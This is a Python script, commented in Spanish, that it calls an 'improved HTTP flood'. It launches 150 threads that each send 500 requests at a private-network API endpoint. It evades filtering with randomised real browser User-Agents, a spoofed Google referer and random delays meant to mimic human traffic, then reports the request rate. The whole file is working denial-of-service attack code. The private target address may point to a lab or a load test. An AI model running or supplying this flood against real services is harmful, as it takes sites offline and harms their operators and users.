import requests
import threading
import time
import random
from fake_useragent import UserAgent

TARGET_URL = "http://192.168.110.41:8080/api/products"
THREADS = 150
REQUESTS_PER_THREAD = 500
success = 0
failed = 0
lock = threading.Lock()

ua = UserAgent()  # Para generar User-Agents reales

def attack():
    global success, failed
    for _ in range(REQUESTS_PER_THREAD):
        try:
            headers = {
                'User-Agent': ua.random,
                'Accept': 'application/json',
                'Accept-Language': 'es-CO,es;q=0.9',
                'Referer': 'http://google.com',
                'X-Requested-With': 'XMLHttpRequest'
            }
            
            # Pequeño delay aleatorio para simular humanos
            time.sleep(random.uniform(0.01, 0.3))
            
            response = requests.get(TARGET_URL, headers=headers, timeout=4)
            
            with lock:
                if response.status_code == 200:
                    success += 1
                else:
                    failed += 1
                    
        except Exception:
            with lock:
                failed += 1

def main():
    start = time.time()
    threads = []
    
    print(f"[+] Iniciando HTTP Flood Mejorado")
    print(f"[+] Threads: {THREADS}")
    print(f"[+] Requests por thread: {REQUESTS_PER_THREAD}")
    
    for _ in range(THREADS):
        t = threading.Thread(target=attack)
        t.start()
        threads.append(t)
    
    for t in threads:
        t.join()
    
    end = time.time()
    duration = end - start
    total_requests = success + failed
    
    print("\n===== RESULTADOS =====")
    print(f"Requests totales: {total_requests}")
    print(f"Requests exitosas: {success}")
    print(f"Requests fallidas: {failed}")
    print(f"Tiempo total: {duration:.2f} segundos")
    print(f"Requests/segundo: {total_requests / duration:.2f}")

if __name__ == "__main__":
    main()
